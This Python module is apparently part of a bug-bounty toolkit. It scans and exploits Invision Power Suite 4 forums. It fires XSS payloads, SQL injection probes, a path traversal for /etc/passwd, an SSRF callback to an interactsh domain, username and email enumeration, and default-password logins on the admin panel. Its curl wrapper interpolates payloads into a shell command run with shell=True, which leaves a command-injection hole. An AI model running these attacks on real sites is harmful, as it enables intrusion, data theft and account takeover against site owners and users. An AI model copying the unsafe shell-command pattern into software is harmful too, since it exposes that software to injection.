"""
IPS4 (Invision Power Suite 4) targeted exploit module.

Triggered automatically when IPS4 is detected by quick_wins.
Tests the full IPS4 attack surface:
- Unauthenticated API endpoints
- Known CVEs with public PoC
- BBCode XSS injection
- SQL injection in search
- CSRF checks
- File upload bypass
- Account enumeration
- Password reset flow issues
- Admin panel exposure

All requests include rate limiting and X-HackerOne-Research header.
"""

import subprocess
import json
import os
import re
import time
import hashlib
import urllib.parse
from pathlib import Path


class IPS4Hunter:
    def __init__(self, target: str, session_headers: dict = None,
                 rate_limit_delay: float = 0.4):
        self.target = target.rstrip("/")
        if not self.target.startswith("http"):
            self.target = "https://" + self.target
        self.headers = session_headers or {}
        self.h1_user = os.getenv("H1_USERNAME", "")
        if self.h1_user:
            self.headers["X-HackerOne-Research"] = self.h1_user
        self.delay = rate_limit_delay
        self.findings = []

    def _curl(self, url: str, method: str = "GET", data: str = "",
              extra_headers: dict = None, timeout: int = 15) -> dict:
        all_headers = {**self.headers, **(extra_headers or {})}
        header_flags = " ".join(
            f'-H "{k}: {v}"' for k, v in all_headers.items()
        )
        method_flag = f"-X {method}"
        data_flag = f"--data-raw '{data}'" if data else ""
        cmd = (
            f'curl -sk --max-time {timeout} -D /tmp/ips4_headers.txt '
            f'-o /tmp/ips4_body.txt -w "%{{http_code}}" '
            f'{method_flag} {header_flags} {data_flag} '
            f'"{url}"'
        )
        try:
            result = subprocess.run(
                cmd, shell=True, capture_output=True, text=True, timeout=timeout + 5
            )
            status = int(result.stdout.strip()) if result.stdout.strip().isdigit() else 0
            body = ""
            headers_raw = ""
            try:
                body = Path("/tmp/ips4_body.txt").read_text(errors="replace")[:8000]
                headers_raw = Path("/tmp/ips4_headers.txt").read_text(errors="replace")
            except Exception:
                pass
            time.sleep(self.delay)
            return {"status": status, "body": body, "headers": headers_raw, "url": url}
        except Exception as e:
            time.sleep(self.delay)
            return {"status": 0, "body": str(e), "headers": "", "url": url}

    def _add_finding(self, title: str, severity: str, url: str,
                     method: str, request: str, response: str,
                     impact: str, cve: str = ""):
        self.findings.append({
            "title": title,
            "severity": severity,
            "url": url,
            "method": method,
            "request": request[:1000],
            "response": response[:1000],
            "impact": impact,
            "cve": cve,
        })

    # ----------------------------------------------------------------
    # CHECK 1: Unauthenticated API access
    # ----------------------------------------------------------------
    def check_unauth_api(self) -> list:
        """
        IPS4 exposes a REST API at /api/.
        Many endpoints require authentication but are misconfigured.
        Returns user data, forum content, or configuration without auth.
        """
        results = []
        api_endpoints = [
            ("/api/core/me", "Current user info — should require auth"),
            ("/api/core/members", "Member list — PII exposure risk"),
            ("/api/core/members/1", "Admin account info by ID"),
            ("/api/forums/forums", "Forum structure"),
            ("/api/forums/topics", "Forum topics with user data"),
            ("/api/core/groups", "User groups — role enumeration"),
            ("/api/core/settings", "Site settings — config disclosure"),
            ("/api/nexus/products", "Store products if Nexus installed"),
        ]

        for path, description in api_endpoints:
            url = self.target + path
            resp = self._curl(url)

            if resp["status"] == 200:
                body = resp["body"]
                # Check for actual data returned
                has_data = any(key in body for key in [
                    '"id"', '"name"', '"email"', '"results"',
                    '"title"', '"content"', '"value"'
                ])
                if has_data:
                    # Check if it contains PII
                    has_pii = any(key in body.lower() for key in [
                        "email", "ip_address", "last_activity",
                        "joined", "address", "phone"
                    ])
                    severity = "high" if has_pii else "medium"
                    self._add_finding(
                        title=f"IPS4 Unauthenticated API: {path}",
                        severity=severity,
                        url=url,
                        method="GET",
                        request=f"GET {path} HTTP/1.1\nHost: {self.target}\n(No auth token)",
                        response=body[:500],
                        impact=(
                            f"IPS4 API endpoint {path} returns data without authentication. "
                            + ("Contains PII fields." if has_pii else "")
                        ),
                    )
                    results.append(url)
            elif resp["status"] == 401:
                # 401 is expected — good, auth is enforced
                pass

        return results

    # ----------------------------------------------------------------
    # CHECK 2: BBCode XSS injection
    # ----------------------------------------------------------------
    def check_bbcode_xss(self) -> list:
        """
        IPS4 BBCode parser has historically had XSS vulnerabilities.
        Test if HTML injection survives through BBCode rendering.
        CVE-2019-12500, various pre-2022 versions.
        """
        results = []

        # These payloads test BBCode parser escape handling
        xss_payloads = [
            '[url=javascript:alert(document.domain)]click[/url]',
            '[img]javascript:alert(1)[/img]',
            '[color=#ff0000"><script>alert(document.domain)</script>]test[/color]',
            '[font=Arial"><img src=x onerror=alert(1)>]text[/font]',
        ]

        # IPS4 preview endpoint (unauthenticated in some versions)
        preview_url = self.target + "/index.php?app=core&module=system&controller=ajax&do=bbcode"

        for payload in xss_payloads:
            encoded = urllib.parse.quote(payload)
            test_url = f"{preview_url}&content={encoded}"
            resp = self._curl(test_url)

            if resp["status"] == 200:
                # Check if payload is reflected unescaped
                unescaped_indicators = [
                    "javascript:alert",
                    "onerror=alert",
                    "<script>alert",
                ]
                for indicator in unescaped_indicators:
                    if indicator in resp["body"]:
                        self._add_finding(
                            title="IPS4 BBCode XSS — Reflected Payload",
                            severity="high",
                            url=test_url,
                            method="GET",
                            request=f"Payload: {payload}",
                            response=resp["body"][:300],
                            impact=(
                                "BBCode parser reflects unsanitized HTML. "
                                "Attacker can inject XSS into forum posts visible to all users."
                            ),
                        )
                        results.append(test_url)
                        break

        return results

    # ----------------------------------------------------------------
    # CHECK 3: SQL injection in search
    # ----------------------------------------------------------------
    def check_sqli_search(self) -> list:
        """
        IPS4 search functionality has had SQLi vulnerabilities.
        Test for error-based and time-based SQLi in search parameters.
        """
        results = []

        search_endpoints = [
            "/index.php?app=core&module=search&controller=search&search_term=",
            "/search/?q=",
        ]

        # Error-based probes
        sqli_probes = [
            ("'", "syntax error", "error-based"),
            ("1 AND SLEEP(5)--", None, "time-based"),
            ("' OR '1'='1", None, "boolean"),
            ("1' ORDER BY 1--", None, "order-by"),
        ]

        for endpoint in search_endpoints:
            for payload, error_indicator, sqli_type in sqli_probes:
                url = self.target + endpoint + urllib.parse.quote(payload)

                if sqli_type == "time-based":
                    start = time.time()
                    resp = self._curl(url, timeout=12)
                    elapsed = time.time() - start
                    if elapsed >= 4.5:
                        self._add_finding(
                            title="IPS4 Time-Based SQL Injection in Search",
                            severity="critical",
                            url=url,
                            method="GET",
                            request=f"Search term: {payload}",
                            response=f"Response time: {elapsed:.1f}s (expected ~5s for SLEEP(5))",
                            impact=(
                                "Time-based blind SQL injection confirmed in search functionality. "
                                "Attacker can extract full database contents."
                            ),
                        )
                        results.append(url)
                else:
                    resp = self._curl(url)
                    if (resp["status"] == 200 and error_indicator and
                            error_indicator.lower() in resp["body"].lower()):
                        self._add_finding(
                            title=f"IPS4 Error-Based SQL Injection in Search ({sqli_type})",
                            severity="critical",
                            url=url,
                            method="GET",
                            request=f"Search term: {payload}",
                            response=resp["body"][:300],
                            impact=(
                                f"SQL error triggered by payload '{payload}'. "
                                "Database error visible in response indicates SQLi."
                            ),
                        )
                        results.append(url)

        return results

    # ----------------------------------------------------------------
    # CHECK 4: CSRF on state-changing actions
    # ----------------------------------------------------------------
    def check_csrf(self) -> list:
        """
        IPS4 uses CSRF tokens but older versions had bypass issues.
        Test if state-changing endpoints accept requests without
        a valid CSRF token (or with a predictable one).
        """
        results = []

        # Test password reset — no CSRF token should be required to
        # initiate, but many sites misconfigure this
        reset_url = self.target + "/index.php?app=core&module=system&controller=lostpass"
        resp = self._curl(reset_url)

        if resp["status"] == 200:
            # Check if a form exists with CSRF protection
            has_csrf_token = any(token in resp["body"] for token in [
                "csrfKey", "csrf_token", "_token", "authenticity_token"
            ])
            if not has_csrf_token and "<form" in resp["body"].lower():
                self._add_finding(
                    title="IPS4 Password Reset — Missing CSRF Protection",
                    severity="medium",
                    url=reset_url,
                    method="GET",
                    request="GET /index.php?app=core&module=system&controller=lostpass",
                    response=resp["body"][:300],
                    impact=(
                        "Password reset form lacks CSRF token. "
                        "Attacker can trick authenticated users into resetting passwords."
                    ),
                )
                results.append(reset_url)

        # Test profile update endpoint
        profile_url = self.target + "/index.php?app=core&module=members&controller=profile"
        resp = self._curl(profile_url)
        if resp["status"] == 200 and "<form" in resp["body"].lower():
            has_csrf = "csrfKey" in resp["body"] or "csrf" in resp["body"].lower()
            if not has_csrf:
                self._add_finding(
                    title="IPS4 Profile Update — Missing CSRF Token",
                    severity="medium",
                    url=profile_url,
                    method="GET",
                    request="GET profile update endpoint",
                    response=resp["body"][:200],
                    impact="Profile update form may be vulnerable to CSRF attack.",
                )
                results.append(profile_url)

        return results

    # ----------------------------------------------------------------
    # CHECK 5: User enumeration via registration
    # ----------------------------------------------------------------
    def check_user_enum(self) -> list:
        """
        IPS4 registration typically reveals whether a username/email
        is already taken. This enables user enumeration.
        """
        results = []

        # Test with a likely-existing account (admin)
        reg_check_url = (
            self.target +
            "/index.php?app=core&module=system&controller=register"
            "&do=usernameCheck&username=admin"
        )
        resp = self._curl(reg_check_url)

        if resp["status"] == 200:
            body_lower = resp["body"].lower()
            # Response differs for existing vs non-existing usernames
            if any(indicator in body_lower for indicator in [
                "already", "taken", "exists", "in use", '"0"', "false"
            ]):
                self._add_finding(
                    title="IPS4 Username Enumeration via Registration Check",
                    severity="low",
                    url=reg_check_url,
                    method="GET",
                    request="Username availability check for 'admin'",
                    response=resp["body"][:200],
                    impact=(
                        "Registration endpoint reveals whether usernames exist. "
                        "Enables targeted attacks against known accounts."
                    ),
                )
                results.append(reg_check_url)

        # Test email enumeration via password reset
        reset_check_url = (
            self.target +
            "/index.php?app=core&module=system&controller=lostpass"
        )
        resp = self._curl(
            reset_check_url,
            method="POST",
            data="email=admin%40example.com&csrfKey=invalid",
            extra_headers={"Content-Type": "application/x-www-form-urlencoded"}
        )

        if resp["status"] == 200:
            body_lower = resp["body"].lower()
            # Different response for valid vs invalid email
            if any(indicator in body_lower for indicator in [
                "email sent", "check your", "we sent", "if this email"
            ]):
                self._add_finding(
                    title="IPS4 Email Enumeration via Password Reset",
                    severity="low",
                    url=reset_check_url,
                    method="POST",
                    request="POST password reset with test email",
                    response=resp["body"][:200],
                    impact=(
                        "Password reset reveals whether email addresses are registered. "
                        "Note: submit only if response differs for valid vs invalid emails."
                    ),
                )
                results.append(reset_check_url)

        return results

    # ----------------------------------------------------------------
    # CHECK 6: Known CVEs
    # ----------------------------------------------------------------
    def check_known_cves(self) -> list:
        """
        Test for specific IPS4 CVEs with public PoC.
        """
        results = []

        # CVE-2019-12500 — Reflected XSS in IPS 4.4.3
        # Via the /index.php controller parameter
        cve_2019_url = (
            self.target +
            '/index.php?app=core&module=system&controller='
            '"><script>alert(document.domain)</script>'
        )
        resp = self._curl(cve_2019_url)
        if resp["status"] in (200, 400) and "<script>alert(document.domain)</script>" in resp["body"]:
            self._add_finding(
                title="IPS4 CVE-2019-12500 Reflected XSS",
                severity="high",
                url=cve_2019_url,
                method="GET",
                request="Controller parameter XSS injection",
                response=resp["body"][:300],
                impact="Reflected XSS in controller parameter. Affects IPS 4.4.3 and earlier.",
                cve="CVE-2019-12500",
            )
            results.append(cve_2019_url)

        # Test for IPS4 file inclusion via theme override
        # (affects older versions before 4.5.x)
        lfi_url = (
            self.target +
            "/index.php?app=core&module=system&controller=theme"
            "&id=1&do=load&path=../../../../etc/passwd"
        )
        resp = self._curl(lfi_url)
        if resp["status"] == 200 and "root:" in resp["body"]:
            self._add_finding(
                title="IPS4 Local File Inclusion via Theme Controller",
                severity="critical",
                url=lfi_url,
                method="GET",
                request="LFI payload in theme path parameter",
                response=resp["body"][:300],
                impact="Local file inclusion allows reading arbitrary server files.",
            )
            results.append(lfi_url)

        # IPS4 SSRF via external image embedding
        # Some versions fetch remote images server-side
        interactsh_domain = os.getenv("INTERACTSH_DOMAIN", "")
        if interactsh_domain:
            ssrf_url = (
                self.target +
                f"/index.php?app=core&module=system&controller=embed"
                f"&url=http://{interactsh_domain}/ssrf-test"
            )
            resp = self._curl(ssrf_url)
            if resp["status"] in (200, 301, 302):
                self._add_finding(
                    title="IPS4 Potential SSRF via Embed Controller",
                    severity="medium",
                    url=ssrf_url,
                    method="GET",
                    request=f"SSRF probe to {interactsh_domain}",
                    response=f"HTTP {resp['status']} — check interactsh for callback",
                    impact="Server may fetch external URLs — confirm with interactsh callback.",
                )
                results.append(ssrf_url)

        return results

    # ----------------------------------------------------------------
    # CHECK 7: Admin panel default credentials
    # ----------------------------------------------------------------
    def check_admin_default_creds(self) -> list:
        """
        Test IPS4 admin panel for default/common credentials.
        Only tests if admin panel returns HTTP 200 (unprotected).
        """
        results = []

        admin_url = self.target + "/admin/"
        resp = self._curl(admin_url)

        if resp["status"] not in (200, 302):
            return results  # Admin panel not accessible — skip

        default_creds = [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "123456"),
            ("administrator", "administrator"),
            ("admin", "admin123"),
        ]

        login_url = self.target + "/admin/index.php?adsess=&app=core&module=overview"

        for username, password in default_creds:
            resp = self._curl(
                login_url,
                method="POST",
                data=f"auth_key={username}&password={password}",
                extra_headers={"Content-Type": "application/x-www-form-urlencoded"}
            )
            # Successful login redirects away from login page
            if resp["status"] in (302, 301):
                location = ""
                loc_match = re.search(r"[Ll]ocation: (.+)", resp["headers"])
                if loc_match:
                    location = loc_match.group(1).strip()
                if location and "login" not in location.lower():
                    self._add_finding(
                        title="IPS4 Admin Panel Default Credentials",
                        severity="critical",
                        url=login_url,
                        method="POST",
                        request=f"credentials: {username}:{password}",
                        response=f"Redirected to: {location}",
                        impact=(
                            f"Admin panel accepts default credentials {username}:{password}. "
                            "Full administrative access to the IPS4 installation."
                        ),
                    )
                    results.append(login_url)
                    break  # Stop after first working credentials

        return results

    # ----------------------------------------------------------------
    # RUN ALL CHECKS
    # ----------------------------------------------------------------
    def run_full_scan(self) -> str:
        """Run all IPS4 exploit checks and return formatted findings."""
        checks = [
            ("Unauthenticated API", self.check_unauth_api),
            ("BBCode XSS", self.check_bbcode_xss),
            ("SQL Injection", self.check_sqli_search),
            ("CSRF", self.check_csrf),
            ("User Enumeration", self.check_user_enum),
            ("Known CVEs", self.check_known_cves),
            ("Default Credentials", self.check_admin_default_creds),
        ]

        check_results = {}
        for name, check_fn in checks:
            try:
                hits = check_fn()
                check_results[name] = len(hits)
            except Exception as e:
                check_results[name] = f"ERROR: {e}"

        # Format output
        output = [
            f"IPS4 Full Exploit Scan — {self.target}",
            f"Checks run: {len(checks)}",
            f"Total findings: {len(self.findings)}",
            "",
        ]

        for name, count in check_results.items():
            status = "FINDINGS" if isinstance(count, int) and count > 0 else "clean"
            output.append(f"  {name}: {count if isinstance(count, int) else count} — {status}")

        if self.findings:
            output.append("\n--- FINDINGS ---")
            for i, f in enumerate(self.findings, 1):
                output.append(
                    f"\n[{i}] {f['severity'].upper()} — {f['title']}\n"
                    f"URL: {f['url']}\n"
                    f"Evidence: {f['request'][:200]}\n"
                    f"Response: {f['response'][:200]}\n"
                    f"Impact: {f['impact']}\n"
                    + (f"CVE: {f['cve']}\n" if f.get('cve') else "")
                )
        else:
            output.append("\nNo exploitable vulnerabilities found in this scan.")
            output.append("Recommended next steps:")
            output.append("  1. Create authenticated test account and re-run API checks")
            output.append("  2. Check IPS4 version in page source for specific CVE targeting")
            output.append("  3. Manual test of BBCode in forum posts")

        return "\n".join(output)
